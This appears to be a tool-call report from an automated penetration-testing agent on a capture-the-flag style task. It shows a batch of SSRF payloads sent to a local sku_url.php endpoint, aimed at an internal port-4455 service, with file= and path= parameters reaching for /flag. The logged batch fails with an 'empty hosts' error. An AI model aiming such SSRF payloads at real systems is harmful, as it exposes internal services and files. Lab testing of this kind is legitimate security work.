# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-4
- **Identifier**: ssrf_4455_creative_paths
- **Call ID**: 3JWbqfs6A8CWsTzkG6bBiwWCCde

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: '\nPOST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nUser-Agent: Mozilla/5.0\nContent-Type: application/x-www-form-urlencoded\nAccept: */*\n\nurl={{PATH}}\n'
paths: \nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Ffile%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fpath%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Ffiles\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatic\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fuploads\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatus\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fhealth\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fversion\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[error] Request #1 failed for '\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Ffile%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fpath%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Ffiles\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatic\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fuploads\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatus\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fhealth\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fversion\n': extract url failed: empty hosts
[info] === Batch Request Summary ===
[info] Total: 1, Success: 0, Filtered: 0, Errors: 1
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3006149521.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 0
Filtered: 0
Errors: 1

--- Request #1 [ERROR] ---
Path: \nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Ffile%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fpath%3D%2Fflag\nhttp%3A%2F%2F127.0.0.1%3A4455%2Ffiles\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatic\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fuploads\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fstatus\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fhealth\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fversion\n
Error: extract url failed: empty hosts


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process...   ERROR    -         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
